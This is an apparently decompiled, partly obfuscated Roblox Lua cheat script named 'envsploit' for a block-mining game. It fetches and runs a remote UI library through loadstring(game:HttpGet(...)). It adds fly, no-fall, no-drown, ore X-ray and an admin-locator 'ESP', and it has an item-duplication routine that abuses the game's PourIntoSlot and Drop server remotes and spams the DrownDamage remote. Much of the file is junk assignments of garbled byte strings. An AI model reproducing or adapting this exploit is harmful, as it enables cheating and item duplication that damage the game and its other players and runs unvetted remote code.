-- This file was generated at discord.gg/syncrypt

local t1 = {
	value2 = 50,
	value7 = {
		__index = {},
		__metatable = nil
	}
}
local t2 = {
	value1 = t1.value2,
	value2 = false,
	value3 = game:GetService("Players"),
	value4 = game:GetService("UserInputService")
}

game:GetService("TextChatService")
t2.value5 = game:GetService("RunService")

local ReplicatedStorage = game:GetService("ReplicatedStorage")
local value1 = t1.value1

t2.value6 = ReplicatedStorage

local Systems = t2.value6:FindFirstChild("Systems")

if Systems then
	t1.value5 = t2.value6.Systems:FindFirstChild("CombatSystem")
	t1.value3 = t1.value5

	if t1.value5 then
		t1.value5 = t1.value1
		t1.value6 = t2.value6.Systems.CombatSystem:FindFirstChild("Network")
		t1.value4 = t1.value6

		if t1.value6 then
			t1.value4 = t2.value6.Systems.CombatSystem.Network:FindFirstChild("FallDamage")
		end

		local value4 = t1.value4
		local value5 = t1.value5

		t1.value3 = value4
		t1.value1 = value5
	end

	Systems = t1.value3
end

t1.value5 = "埂@\174\11|\235\235\158I\26i\229\242\235f\166\237%p1\127\147\170\140\140ձ\16v\142\226\t\224JT6\26\179M\200\200D\170\172:\231\15\1886\253\127\20\252/}\254\201\1\215\208"
t1.value1 = value1
t2.value7 = Systems

local s1 = "https://raw.githubusercontent.com/deividcomsono/Obsidian/main/"

t1.value5 = "game"
t1.value3 = loadstring
t1.value4 = game
t1.value7 = s1 .. "Library.lua"
t1.value3 = t1.value3(t1.value4:HttpGet(t1.value7))()
t2.value8 = t1.value3
t1.value3 = loadstring
t1.value5 = game
t1.value6 = s1 .. "addons/ThemeManager.lua"
t1.value3 = t1.value3(t1.value5:HttpGet(t1.value6))()
t1.value4 = loadstring
t1.value7 = game

local v9 = s1 .. "addons/SaveManager.lua"

t1.value4 = t1.value4(t1.value7:HttpGet(v9))()
t1.value5 = t2.value8.Options
t1.value7 = t2.value8.Toggles
t2.value9 = t1.value7
t2.value8.ForceCheckbox = false
t2.value8.ShowToggleFrameInKeybinds = true
t1.value7 = t2.value3.LocalPlayer
t2.value10 = t1.value7

local TouchEnabled = t2.value4.TouchEnabled

t1.value7 = TouchEnabled

if TouchEnabled then
	t1.value7 = not t2.value4.KeyboardEnabled
end

t2.value11 = false
t2.value12 = 60
t2.value13 = 60
t2.value14 = nil
t2.value15 = {
	W = false,
	A = false,
	S = false,
	D = false,
	Up = false,
	Down = false
}
t2.value16 = nil

-- Mobile Fly controls: directional pad plus vertical arrows (no jump button).
local flyMobileGui = nil
local function setFlyMobileControls(enabled)
    if flyMobileGui then
        flyMobileGui:Destroy()
        flyMobileGui = nil
    end
    for _, key in ipairs({"W", "A", "S", "D", "Up", "Down"}) do
        t2.value15[key] = false
    end
    if not enabled or not t2.value4.TouchEnabled then
        return
    end

    local playerGui = t2.value10:FindFirstChildOfClass("PlayerGui") or t2.value10:WaitForChild("PlayerGui")
    local gui = Instance.new("ScreenGui")
    gui.Name = "TerraformFlyMobileControls"
    gui.ResetOnSpawn = false
    gui.IgnoreGuiInset = true
    gui.DisplayOrder = 20
    gui.Parent = playerGui
    flyMobileGui = gui

    local function makeButton(label, key, position, size)
        local button = Instance.new("TextButton")
        button.Name = key .. "Button"
        button.AnchorPoint = Vector2.new(0.5, 0.5)
        button.Position = position
        button.Size = size or UDim2.fromOffset(48, 48)
        button.BackgroundColor3 = Color3.fromRGB(55, 55, 55)
        button.BackgroundTransparency = 0.2
        button.Text = label
        button.TextColor3 = Color3.new(1, 1, 1)
        button.TextSize = 24
        button.Font = Enum.Font.GothamBold
        button.AutoButtonColor = true
        button.Parent = gui
        local corner = Instance.new("UICorner")
        corner.CornerRadius = UDim.new(0, 10)
        corner.Parent = button
        button.InputBegan:Connect(function(input)
            if input.UserInputType == Enum.UserInputType.Touch or input.UserInputType == Enum.UserInputType.MouseButton1 then
                t2.value15[key] = true
            end
        end)
        button.InputEnded:Connect(function(input)
            if input.UserInputType == Enum.UserInputType.Touch or input.UserInputType == Enum.UserInputType.MouseButton1 then
                t2.value15[key] = false
            end
        end)
    end

    -- Keep the original WASD movement-pad positions unchanged.
    makeButton("W", "W", UDim2.new(1, -154, 1, -166))
    makeButton("A", "A", UDim2.new(1, -206, 1, -114))
    makeButton("S", "S", UDim2.new(1, -154, 1, -114))
    makeButton("D", "D", UDim2.new(1, -102, 1, -114))
    -- Vertical arrows sit above the Roblox jump button area.
    makeButton("↑", "Up", UDim2.new(1, -92, 1, -270), UDim2.fromOffset(48, 48))
    makeButton("↓", "Down", UDim2.new(1, -92, 1, -216), UDim2.fromOffset(48, 48))
end

function t2.value17()
	local Character = t2.value10.Character or t2.value10.CharacterAdded:Wait()

	return Character, Character:FindFirstChildOfClass("Humanoid"), Character:FindFirstChild("HumanoidRootPart")
end

t2.value16 = nil

function t2.value18(p1)
	t2.value11 = p1

	if t2.value14 then
		t2.value14:Disconnect()
	end

	local _, v13, v14 = t2.value17()

	if not (v13 and v14) then
		return
	end

	if p1 then
        setFlyMobileControls(true)
		v13.PlatformStand = true
		v13.AutoRotate = false
		t2.value16 = Instance.new("VectorForce")
		t2.value16.Name = "FlyGravity"

		local Attachment = Instance.new("Attachment")

		Attachment.Name = "FlyAttachment"
		Attachment.Parent = v14
		t2.value16.Attachment0 = Attachment
		t2.value16.RelativeTo = Enum.ActuatorRelativeTo.World
		t2.value16.ApplyAtCenterOfMass = true
		t2.value16.Parent = v14
		t2.value16.Force = Vector3.new(0, v14.AssemblyMass * workspace.Gravity, 0)
		t2.value16.Parent = v14
		t2.value14 = t2.value5.RenderStepped:Connect(function()
			if not (t2.value11 and v14.Parent) then
				return
			end

			local CurrentCamera = workspace.CurrentCamera
			local vector3 = Vector3.new(CurrentCamera.CFrame.LookVector.X, 0, CurrentCamera.CFrame.LookVector.Z)
			local vector32 = Vector3.new(CurrentCamera.CFrame.RightVector.X, 0, CurrentCamera.CFrame.RightVector.Z)

			if vector3.Magnitude > 0 then
				vector3 = vector3.Unit
			end

			if vector32.Magnitude > 0 then
				vector32 = vector32.Unit
			end

			local vector33 = Vector3.zero

			if t2.value15.W then
				vector33 = vector33 + vector3
			end

			if t2.value15.S then
				vector33 = vector33 - vector3
			end

			if t2.value15.D then
				vector33 = vector33 + vector32
			end

			if t2.value15.A then
				vector33 = vector33 - vector32
			end

			if not (vector33.Magnitude > 0) then
				v20 = 0

				if t2.value15.Up then
					v20 = t2.value13
				else
					if not t2.value15.Down then
						v14.AssemblyLinearVelocity = Vector3.new(vector33.X, v20, vector33.Z)
						v14.AssemblyAngularVelocity = Vector3.zero

						return
					end

					v20 = -t2.value13
				end

				v14.AssemblyLinearVelocity = Vector3.new(vector33.X, v20, vector33.Z)
				v14.AssemblyAngularVelocity = Vector3.zero

				return
			end

			vector33 = vector33.Unit * t2.value12

			local n1 = 0

			if t2.value15.Up then
				n1 = t2.value13
			else
				if not t2.value15.Down then
					v14.AssemblyLinearVelocity = Vector3.new(vector33.X, n1, vector33.Z)
					v14.AssemblyAngularVelocity = Vector3.zero

					return
				end

				n1 = -t2.value13
			end

			v14.AssemblyLinearVelocity = Vector3.new(vector33.X, n1, vector33.Z)
			v14.AssemblyAngularVelocity = Vector3.zero
		end)

		return
	end

    setFlyMobileControls(false)
	if not t2.value16 then
		v13.PlatformStand = false
		v13.AutoRotate = true
		v14.AssemblyLinearVelocity = Vector3.zero
		v14.AssemblyAngularVelocity = Vector3.zero

		return
	end

	t2.value16:Destroy()
	t2.value16 = nil
	v13.PlatformStand = false
	v13.AutoRotate = true
	v14.AssemblyLinearVelocity = Vector3.zero
	v14.AssemblyAngularVelocity = Vector3.zero
end
function t2.value19()
	local Character = t2.value10.Character

	if not Character then
		return
	end

	local HumanoidRootPart = Character:FindFirstChild("HumanoidRootPart")

	if not HumanoidRootPart then
		return
	end

	local CurrentCamera = workspace.CurrentCamera
	local CameraType = CurrentCamera.CameraType
	local CameraSubject = CurrentCamera.CameraSubject
	local MouseBehavior = t2.value4.MouseBehavior
	local MouseIconEnabled = t2.value4.MouseIconEnabled
	local CFrame_ = CurrentCamera.CFrame
	local Position = CFrame_.Position
	local LookVector = CFrame_.LookVector
	local v31 = -LookVector.X
	local v32 = -LookVector.Z
	local u33 = math.atan2(v31, v32)
	local Y = LookVector.Y
	local u35 = math.asin(Y)

	CurrentCamera.CameraType = Enum.CameraType.Scriptable
	t2.value4.MouseBehavior = Enum.MouseBehavior.LockCenter

	local connection = t2.value5.RenderStepped:Connect(function()
		local mouseDelta = t2.value4:GetMouseDelta()

		u33 = u33 - mouseDelta.X * 0.002

		local v38 = u35 - mouseDelta.Y * 0.002

		u35 = math.clamp(v38, -1.5, 1.5)
		CurrentCamera.CFrame = CFrame.new(Position) * CFrame.Angles(0, u33, 0) * CFrame.Angles(u35, 0, 0)
	end)

	local function v39()
		if not connection then
			CurrentCamera.CameraType = CameraType
			CurrentCamera.CameraSubject = CameraSubject
			t2.value4.MouseBehavior = MouseBehavior
			t2.value4.MouseIconEnabled = MouseIconEnabled

			return
		end

		connection:Disconnect()
		CurrentCamera.CameraType = CameraType
		CurrentCamera.CameraSubject = CameraSubject
		t2.value4.MouseBehavior = MouseBehavior
		t2.value4.MouseIconEnabled = MouseIconEnabled
	end

	t2.value8:Notify({
		Title = "envsploit",
		Description = "Starting Dupe..",
		Time = 1
	})

	local CFrame_2 = HumanoidRootPart.CFrame
	local cFrame = CFrame_2 * CFrame.new(0, -200000, 0)

	task.spawn(function()
		local now = tick()

		while tick() - now < 4.5 and HumanoidRootPart.Parent do
			HumanoidRootPart.CFrame = cFrame
			t2.value5.RenderStepped:Wait()
			HumanoidRootPart.CFrame = CFrame_2
			t2.value5.Heartbeat:Wait()
		end
	end)
	task.wait(1.5)
	t2.value8:Notify({
		Title = "envsploit",
		Description = "Duplicating! Please wait.. :)",
		Time = 1
	})

	local PourIntoSlot = t2.value6.Systems.InventorySystem.Network.PourIntoSlot
	local Drop = t2.value6.Systems.DropsSystem.Network.Drop
	local u45 = nil

	local function v46()
		u45 = require(t2.value6.Client.States.HotbarState).getCurrentHotbarSlot()
	end

	u45 = 8
	pcall(v46)

	local v47 = u45

	PourIntoSlot:InvokeServer({
		slot = tostring(v47),
		container = t2.value10
	}, {
		slot = "50",
		container = t2.value10
	}, 1024)
	task.wait()

	local t3 = {
		slot = "50",
		container = t2.value10
	}
	local v49 = u45

	PourIntoSlot.InvokeServer(PourIntoSlot, t3, {
		slot = tostring(v49),
		container = t2.value10
	}, 1024)
	task.wait()

	local v50 = u45

	PourIntoSlot:InvokeServer({
		slot = tostring(v50),
		container = t2.value10
	}, {
		slot = "50",
		container = t2.value10
	}, 1024)
	task.wait(0.2)
	Drop:InvokeServer({
		qty = 1024,
		throwDirection = Vector3.new(0, 0, 0),
		slot = "50"
	})
	task.wait(1)

	if not HumanoidRootPart.Parent then
		v39()

		return
	end

	HumanoidRootPart.CFrame = CFrame_2
	HumanoidRootPart.AssemblyLinearVelocity = Vector3.zero
	t2.value8:Notify({
		Title = "envsploit",
		Description = "Finished duplicating! If it didn\'t work, try again. It doesn\'t work sometimes.",
		Time = 3
	})
	v39()
end

if not t1.value7 then
	local InputBegan = t2.value4.InputBegan

	function t1.value9(p2, p3)
		if p3 then
			return
		end

		if p2.KeyCode == Enum.KeyCode.W then
			t2.value15.W = true

			return
		end

		if p2.KeyCode == Enum.KeyCode.A then
			t2.value15.A = true

			return
		end

		if p2.KeyCode == Enum.KeyCode.S then
			t2.value15.S = true

			return
		end

		if p2.KeyCode == Enum.KeyCode.D then
			t2.value15.D = true

			return
		end

		if p2.KeyCode == Enum.KeyCode.Space then
			t2.value15.Up = true

			return
		end

		if p2.KeyCode ~= Enum.KeyCode.LeftControl then
			return
		end

		t2.value15.Down = true
	end

	InputBegan:Connect(t1.value9)

	local InputEnded = t2.value4.InputEnded

	function t1.value9(p4)
		if p4.KeyCode == Enum.KeyCode.W then
			t2.value15.W = false

			return
		end

		if p4.KeyCode == Enum.KeyCode.A then
			t2.value15.A = false

			return
		end

		if p4.KeyCode == Enum.KeyCode.S then
			t2.value15.S = false

			return
		end

		if p4.KeyCode == Enum.KeyCode.D then
			t2.value15.D = false

			return
		end

		if p4.KeyCode == Enum.KeyCode.Space then
			t2.value15.Up = false

			return
		end

		if p4.KeyCode ~= Enum.KeyCode.LeftControl then
			return
		end

		t2.value15.Down = false
	end

	InputEnded:Connect(t1.value9)
end

local value8 = t2.value8

t1.value12 = 26051861622627
t1.value11 = "\1692\210\222/"
t1.value8 = "CreateWindow"
t1.value12 = "</M\1825\23 \213Q"
t1.value15 = 22979980634572
t1.value13 = "\230̠\142"
t1.value17 = "`\248\187gȨ\224r\189\128"
t1.value8 = value8:CreateWindow({
	Title = "envsploit",
	Footer = "version: 1.0",
	Icon = 95816097006870,
	NotifySide = "Right",
	ShowCustomCursor = not t1.value7
})
t2.value20 = t1.value8
t1.value8 = t2.value20
t1.value9 = t1.value8.SetCornerRadius
t1.value19 = 10146448527988
t1.value9(t1.value8, 15)
t1.value16 = 20871772562935
t1.value20 = "\209\199%\25:|4"

local value20 = t2.value20

t1.value13 = 24140874755049
t1.value15 = 3915163240223

local Info = value20:AddKeyTab("Info", "file-text")
local value202 = t2.value20
local AddTab = value202.AddTab

t1.value15 = "~\227@\8"
t1.value10 = AddTab
t1.value10 = t1.value10(value202, "Main", "user")
t1.value11 = t2.value20
t1.value12 = t1.value11.AddTab
t1.value17 = 10160464695931
t1.value21 = "\187m\210\219F\252\182"
t1.value12 = t1.value12(t1.value11, "Credits", "circle-star")

local value203 = t2.value20

t1.value18 = value203.AddTab
t1.value14 = "=\127]د\154\190\222"
t1.value18 = t1.value18(value203, "UI Settings", "settings")
t1.value8 = {
	Start = Info,
	Main = t1.value10,
	Credits = t1.value12,
	["UI Settings"] = t1.value18
}
t1.value11 = "H;\162\t#"
t1.value16 = 29111237571827
t1.value9 = t1.value8.Start

local AddLabel = t1.value9.AddLabel

t1.value13 = 34634201202431
t1.value24 = 23735561906988
t1.value19 = 16313661644204
AddLabel(t1.value9, {
	Text = "This script is in BETA.\nYou will find bugs, so please if you find one message me on Discord.\ndsc.gg/envsploit\n\nHope you enjoy my script!",
	DoesWrap = true,
	Size = 16
})
t1.value13 = 26911521173747
t1.value12 = "\185yת\210\194"

local Combat = t1.value8.Main:AddLeftGroupbox("Combat", "sword")

t1.value26 = 14995557423942
t1.value12 = "\6S#\29"

local Player = t1.value8.Main:AddLeftGroupbox("Player", "user")

t1.value29 = 17450653261758
t1.value9 = "AddButton"
Player:AddButton({
	Text = "Safe Reset Character",
	Func = function()
		game:GetService("Players").LocalPlayer.Character:FindFirstChild("HumanoidRootPart").CFrame = CFrame.new(0, -500000, 0)
		task.wait(2.5)
		pcall(function()
			game:GetService("Players").LocalPlayer.Character:FindFirstChild("Humanoid").Health = 0
		end)

		for _ = 1, 50 do
			game:GetService("ReplicatedStorage").Systems.CombatSystem.Network.DrownDamage:FireServer()
		end
	end,
	DoubleClick = true,
	Disabled = false,
	Visible = true,
	Risky = false
})
t1.value15 = 6348007984012
t1.value13 = "\192D\156\197}I\187뚆H\\\164s\245"
t1.value29 = 32788150762404
t1.value19 = 12681946715921
t1.value15 = "\203\210\233\192"
t1.value17 = 24072388766665
t1.value16 = "\185\176\235XT\\<A\r\127b"
t1.value14 = "\131\165\139V\21\218x\19"
t1.value20 = "q\188\27\7\224*u"
t1.value9 = "AddButton"
t1.value22 = "J\19\212\23\135"
t1.value9 = Player.AddButton
t1.value17 = false
t1.value30 = 11428130346185

local t4 = {
	Text = "Reset Character",
	Func = function()
		pcall(function()
			game:GetService("Players").LocalPlayer.Character:FindFirstChild("Humanoid").Health = 0
		end)

		for _ = 1, 50 do
			game:GetService("ReplicatedStorage").Systems.CombatSystem.Network.DrownDamage:FireServer()
		end
	end,
	DoubleClick = true,
	Disabled = t1.value17,
	Visible = true,
	Risky = true
}

t1.value13 = "|\2F\183"
t1.value15 = 21888037873616
t1.value9(Player, t4)
t1.value9 = "AddDivider"
t1.value14 = 17454066982847
t1.value9 = Player.AddDivider
t1.value19 = 20532554507609
t1.value9(Player)
t1.value9 = Player.AddToggle

function t1.value15(p5)
	local v65

	if p5 == true then
		v65 = t2.value2 ~= false
	else
		v65 = false
	end

	if v65 then
		local value82 = t2.value8

		value82.Notify(value82, {
			Title = "envsploit",
			Description = "Fly enabled!",
			Time = 3
		})
	else
		local v67

		if p5 == false then
			v67 = t2.value2 ~= false
		else
			v67 = false
		end

		if not v67 then
			t2.value18(p5)

			return
		end

		t2.value8:Notify({
			Title = "envsploit",
			Description = "Fly disabled!",
			Time = 3
		})
	end

	t2.value18(p5)
end

t1.value17 = 11659602007349
t1.value22 = 23177586698792
t1.value9 = t1.value9(Player, "FlyToggle", {
	Text = "Fly",
	Default = false,
	Callback = t1.value15
})
t1.value17 = "\131"
t1.value32 = 10842294719416
t1.value14 = 32879607364558
t1.value33 = 13876307401021
t1.value16 = 3207005537749
t1.value29 = 26802673840320
t1.value14 = "Ғ\224\5.\187h\6F\233i\245=\130\153"
t1.value17 = true

local AddKeyPicker = t1.value9.AddKeyPicker

t1.value29 = "\166\237\225\187:\14"
t1.value20 = 7312846245197
t1.value11 = {
	Default = "X",
	Mode = "Toggle",
	SyncToggleState = t1.value17,
	Text = "Fly",
	NoUI = false
}
t1.value16 = 22013641402378
t1.value14 = 18215467393314
AddKeyPicker(t1.value9, "FlyKeybind", t1.value11)
t1.value17 = 31069088004227
t1.value13 = "\230\'\130\246"
t1.value15 = "\206\210s\176\7ְ\224\253"
t1.value19 = "O\27\144"
t1.value9 = Player.AddSlider

function t1.value22(p6)
	t2.value12 = p6
end

t1.value10 = {
	Text = "Fly Speed",
	Default = 60,
	Min = 10,
	Max = 500,
	Rounding = 0,
	Suffix = " studs/s",
	Callback = t1.value22
}
t1.value30 = "Q\163^\n\143ƫR"
t1.value35 = 1278156751443
t1.value9(Player, "FlySpeed", t1.value10)
t1.value13 = "*\194\r\'"
t1.value15 = 11470578996445
t1.value14 = 34651139817223
t1.value17 = 25662076022445
t1.value36 = 10745588929419
t1.value37 = "퇨\135m`8"
t1.value17 = ";\17\230\128ÞO"
t1.value16 = 22470645131487
t1.value19 = "\145|\250"
t1.value22 = 31580094380401
t1.value9 = "AddSlider"
t1.value20 = 11900865009061
t1.value9 = Player.AddSlider
t1.value25 = "yC\235\206xk\140V"
t1.value38 = 23804126407500
t1.value33 = 190296375384

function t1.value22(p7)
	t2.value13 = p7
end

t1.value9(Player, "VerticalSpeed", {
	Text = "Vertical Speed",
	Default = 60,
	Min = 10,
	Max = 500,
	Rounding = 0,
	Suffix = " studs/s",
	Callback = t1.value22
})
Player:AddLabel("Space = Up")
t1.value33 = "\133\167@\127\254\138\200"
t1.value9 = "AddLabel"

local AddLabel2 = Player.AddLabel

t1.value25 = 29089362556137
t1.value9 = AddLabel2
t1.value16 = 10332878443211
t1.value9(Player, "Left Ctrl = Down")
Player:AddDivider()
t2.value21 = false
t2.value22 = false
t2.value23 = 0
t2.value24 = 0
t1.value19 = 30453298968420
t1.value9 = "AddToggle"
t1.value9 = Player.AddToggle
t1.value14 = "\246\150O\185\239\24\138"

function t1.value14(p8)
	local v70

	if p8 == true then
		v70 = t2.value2 ~= false
	else
		v70 = false
	end

	if v70 then
		t2.value8:Notify({
			Title = "envsploit",
			Description = "No Fall enabled!",
			Time = 3
		})
	else
		local v71

		if p8 == false then
			v71 = t2.value2 ~= false
		else
			v71 = false
		end

		if not v71 then
			t2.value21 = p8

			return
		end

		t2.value8:Notify({
			Title = "envsploit",
			Description = "No Fall disabled!",
			Time = 3
		})
	end

	t2.value21 = p8
end

t1.value9(Player, "NFallToggle", {
	Text = "No Fall",
	Default = false,
	Callback = t1.value14
})
t1.value16 = 23120351390222
t1.value9 = "AddToggle"
t1.value17 = "it\207\3\31K\185\169\171\3\209\199"

local AddToggle = Player.AddToggle

t1.value14 = "$I\211\'\na\129gZ\175\2433\181YV"
t1.value19 = 4633857263725
t1.value20 = 1812286702411
t1.value9 = AddToggle

function t1.value14(p9)
	local v73

	if p9 == true then
		v73 = t2.value2 ~= false
	else
		v73 = false
	end

	if v73 then
		t2.value8:Notify({
			Title = "envsploit",
			Description = "No Drown Damage enabled!",
			Time = 3
		})
	else
		local v74

		if p9 == false then
			v74 = t2.value2 ~= false
		else
			v74 = false
		end

		if not v74 then
			t2.value22 = p9

			return
		end

		local value82 = t2.value8

		value82.Notify(value82, {
			Title = "envsploit",
			Description = "No Drown Damage disabled!",
			Time = 3
		})
	end

	t2.value22 = p9
end

local value18 = {
	Text = "No Drown Damage",
	Default = false,
	Callback = t1.value14
}

t1.value40 = "Q\180\22\234"
t1.value18 = value18
t1.value9(Player, "NDrownToggle", t1.value18)

local task_ = task

t1.value18 = "spawn"
t1.value19 = 5969011165915
t1.value16 = 8221047033588
task_[t1.value18](function()
	while task.wait() do
		if t2.value23 > 20 then
			local now = tick()

			if now - t2.value24 >= 0.1 then
				local value82 = t2.value8
				local value23 = t2.value23

				value82:Notify({
					Title = "envsploit No Fall",
					Description = "Blocked Damage (" .. tostring(value23) .. ")",
					Time = 2
				})
				t2.value24 = now
			end

			t2.value23 = 0
		end
	end
end)

local Exploits = t1.value8.Main:AddRightGroupbox("Exploits", "bug")

t1.value9 = t1.value8.Main
t1.value42 = ",R\218\25H27"
t1.value14 = "\168ߏ"
t1.value18 = t1.value9:AddRightGroupbox("Visuals", "eye")
t1.value19 = "zxE\244ꖣ\237"
t1.value9 = nil
t2.value25 = {}
t1.value14 = Color3.fromRGB
t1.value29 = "\5\243S\131\129S_"
t1.value30 = 180
t1.value20 = 180
t1.value22 = 180
t1.value19 = t1.value14(t1.value20, t1.value30, t1.value22)
t1.value20 = Color3.fromRGB
t1.value26 = 220
t1.value22 = 220
t1.value30 = t1.value20(t1.value22, 220, t1.value26)
t1.value16 = {
	fill = t1.value19,
	outline = t1.value30
}
t1.value22 = 30901649258549
t1.value30 = "@\160&\163\204\r\180\4"
t1.value28 = 28672049706023
t1.value29 = "\181\240\237\243"
t1.value33 = "rĢ.)KF"
t1.value22 = "Color3"
t1.value20 = Color3.fromRGB
t1.value29 = 50
t1.value22 = 50
t1.value30 = t1.value20(t1.value22, t1.value29, 50)
t1.value33 = 23191639878191
t1.value25 = "\153\152\156U\166\15\219"
t1.value29 = Color3
t1.value37 = "\19\202(HB\234d"
t1.value33 = 100
t1.value35 = 22024154097679
t1.value22 = t1.value29.fromRGB
t1.value25 = 100
t1.value26 = 100
t1.value29 = t1.value22(t1.value26, t1.value25, t1.value33)
t1.value14 = {
	fill = t1.value30,
	outline = t1.value29
}
t1.value25 = "\128o\247Q"
t1.value33 = 27382495523278
t1.value22 = Color3.fromRGB
t1.value37 = 29417785357698
t1.value26 = 100
t1.value25 = 200
t1.value29 = t1.value22(t1.value26, t1.value25, 255)
t1.value25 = Color3
t1.value37 = 255
t1.value44 = 19507910468476
t1.value42 = "\202\239\16~+2\135"
t1.value26 = t1.value25.fromRGB
t1.value33 = 180
t1.value28 = 230
t1.value25 = t1.value26(t1.value33, t1.value28, t1.value37)
t1.value20 = {
	fill = t1.value29,
	outline = t1.value25
}
t1.value33 = 7776075714085
t1.value28 = "5L+q"
t1.value32 = 21548387346226
t1.value26 = Color3.fromRGB
t1.value42 = 3860875790085
t1.value33 = 255
t1.value28 = 255
t1.value45 = 18884947632729
t1.value25 = t1.value26(t1.value33, t1.value28, 50)
t1.value33 = Color3.fromRGB
t1.value37 = 255
t1.value21 = "\254p\20\209\242#\226"
t1.value35 = 255
t1.value28 = t1.value33(t1.value37, t1.value35, 150)
t1.value22 = {
	fill = t1.value25,
	outline = t1.value28
}
t1.value42 = 25313811836427
t1.value37 = 27523406836240
t1.value33 = Color3.fromRGB
t1.value35 = 255
t1.value37 = 50
t1.value32 = "\130%C\230\200\8`"
t1.value42 = 50
t1.value21 = 14115535608237
t1.value28 = t1.value33(t1.value37, t1.value35, t1.value42)
t1.value35 = Color3.fromRGB(100, 255, 100)

local value26 = {
	fill = t1.value28,
	outline = t1.value35
}

t1.value46 = "\28=\216j0\174\11"
t1.value26 = value26
t1.value32 = "]=\5\228"
t1.value35 = "V6G\172\5\164c\1430\135y#"
t1.value42 = 15270318971846
t1.value37 = Color3.fromRGB
t1.value42 = 255
t1.value32 = 50
t1.value35 = t1.value37(t1.value42, t1.value32, 50)
t1.value21 = "Color3"
t1.value47 = "\17\222-\223"
t1.value42 = Color3.fromRGB
t1.value24 = 150
t1.value21 = 255
t1.value32 = t1.value42(t1.value21, t1.value24, 150)

local value33 = {
	fill = t1.value35,
	outline = t1.value32
}

t1.value21 = 19541320606603
t1.value33 = value33
t1.value42 = Color3.fromRGB
t1.value24 = 50
t1.value21 = 50
t1.value32 = t1.value42(t1.value21, t1.value24, 255)
t1.value24 = Color3.fromRGB(100, 100, 255)
t1.value37 = {
	fill = t1.value32,
	outline = t1.value24
}
t1.value24 = Color3.fromRGB(255, 200, 200)

local color3 = Color3.fromRGB

t1.value31 = 230
t1.value46 = "\3T7\164T\254\150"
t1.value43 = 230

local color32 = color3(255, t1.value31, t1.value43)
local value42 = {
	fill = t1.value24,
	outline = color32
}

t1.value31 = "~xJO"
t1.value42 = value42

local color33 = Color3.fromRGB

t1.value36 = "b\232\17\187֗\29"
t1.value43 = 50
t1.value31 = 150

local color34 = color33(255, t1.value31, t1.value43)
local color35 = Color3.fromRGB

t1.value36 = 200
t1.value43 = 255
t1.value31 = color35(t1.value43, t1.value36, 100)
t1.value21 = {
	fill = color34,
	outline = t1.value31
}
t1.value48 = 11736423978329
t1.value9 = {
	iron_ore = t1.value16,
	coal_ore = t1.value14,
	diamond_ore = t1.value20,
	gold_ore = t1.value22,
	emerald_ore = t1.value26,
	redstone_ore = t1.value33,
	lapis_ore = t1.value37,
	nether_quartz_ore = t1.value42,
	copper_ore = t1.value21
}

local xrayActive = false
local xrayAddedConnection = nil
local xrayQueue = {}

function t1.value16()
	xrayActive = false
	if xrayAddedConnection then
		xrayAddedConnection:Disconnect()
		xrayAddedConnection = nil
	end
	table.clear(xrayQueue)

	for k, v in pairs(t2.value25) do
		if v then
			v:Destroy()
		end

		t2.value25[k] = nil
	end
end

t1.value26 = "\143v\172{"
t1.value29 = 21777660323741
t2.value26 = t1.value9
t2.value27 = t1.value16
t2.value28 = nil

local function getOreMaterial(part)
	local ok, variant = pcall(function()
		return part.MaterialVariant
	end)
	if not ok or variant == nil or tostring(variant) == "" then
		return nil
	end

	local material = string.lower(tostring(variant))
	-- Keep coal_ore as-is; also normalize ore_coal to coal_ore.
	if material:sub(1, 4) == "ore_" then
		material = material:sub(5) .. "_ore"
	end
	return material
end

local function applyOreHighlight(part)
	if not part or not part:IsA("BasePart") or t2.value25[part] then
		return
	end

	local material = getOreMaterial(part)
	local oreStyle = material and t2.value26[material]
	if not oreStyle then
		return
	end

	local Highlight = Instance.new("Highlight")
	Highlight.FillColor = oreStyle.fill
	Highlight.OutlineColor = oreStyle.outline
	Highlight.FillTransparency = 0.4
	Highlight.DepthMode = Enum.HighlightDepthMode.AlwaysOnTop
	Highlight.Adornee = part
	Highlight.Parent = part
	t2.value25[part] = Highlight
end

function t2.value28(p10)
	-- Initial scan includes ores nested inside map chunks.
	for _, v in ipairs(p10:GetDescendants()) do
		applyOreHighlight(v)
	end

	-- New map parts are queued; a lightweight 0.1s loop processes them.
	if xrayAddedConnection then
		xrayAddedConnection:Disconnect()
	end
	xrayActive = true
	xrayAddedConnection = p10.DescendantAdded:Connect(function(v)
		table.insert(xrayQueue, v)
	end)

	task.spawn(function()
		while xrayActive and p10.Parent do
			task.wait(0.1)
			if not xrayActive then
				break
			end
			local batch = xrayQueue
			xrayQueue = {}
			for _, part in ipairs(batch) do
				applyOreHighlight(part)
			end
		end
	end)
end
function t1.value36(p11)
	if p11 then
		return p11:FindFirstChild("HumanoidRootPart") or (p11.PrimaryPart or p11:FindFirstChildWhichIsA("BasePart"))
	else
		return nil
	end
end

t1.value28 = 39599292434
t1.value37 = "t\31\f\14OE\255\200"

function t1.value43()
	local Character = t2.value10.Character

	if Character then
		return Character, Character:FindFirstChildOfClass("Humanoid"), Character:FindFirstChild("HumanoidRootPart")
	else
		return nil, nil, nil
	end
end
function t1.value25(p12)
	local v101

	if p12 == true then
		v101 = t2.value2 ~= false
	else
		v101 = false
	end

	if v101 then
		t2.value8:Notify({
			Title = "envsploit",
			Description = "X-Ray enabled!",
			Time = 3
		})

		local Map = workspace:FindFirstChild("Map")

		if Map then
			t2.value27()
			t2.value28(Map)

			return
		else
			return
		end
	end

	local v103

	if p12 == false then
		v103 = t2.value2 ~= false
	else
		v103 = false
	end

	if not v103 then
		return
	end

	t2.value8:Notify({
		Title = "envsploit",
		Description = "X-Ray disabled!",
		Time = 3
	})
	t2.value27()
end

local value19 = {
	Text = "X-Ray",
	Default = false,
	Callback = t1.value25
}
local AddToggle2 = t1.value18.AddToggle

t1.value19 = value19
t1.value23 = AddToggle2
t1.value23(t1.value18, "XrayToggle", t1.value19)
t2.value29 = false
t1.value28 = 17713958625336
t1.value26 = 6553609325547
t1.value37 = 29166342337805
t1.value25 = "\14X޾"
t1.value23 = t1.value18.AddToggle

function t1.value46(p13)
	if p13 and p13.Parent then
		local Humanoid = p13:FindFirstChildOfClass("Humanoid")

		return not Humanoid and true or Humanoid.Health > 0
	else
		return false
	end
end
function t1.value33(p14)
	t2.value29 = p14

	local v107

	if p14 == true then
		v107 = t2.value2 ~= false
	else
		v107 = false
	end

	if v107 then
		t2.value8:Notify({
			Title = "envsploit",
			Description = "Marker ESP enabled!",
			Time = 3
		})
		game:GetService("Players").LocalPlayer:SetAttribute("MarkerSystem_AdminLocatorEnabled", t2.value29)

		return
	end

	local v108

	if p14 == false then
		v108 = t2.value2 ~= false
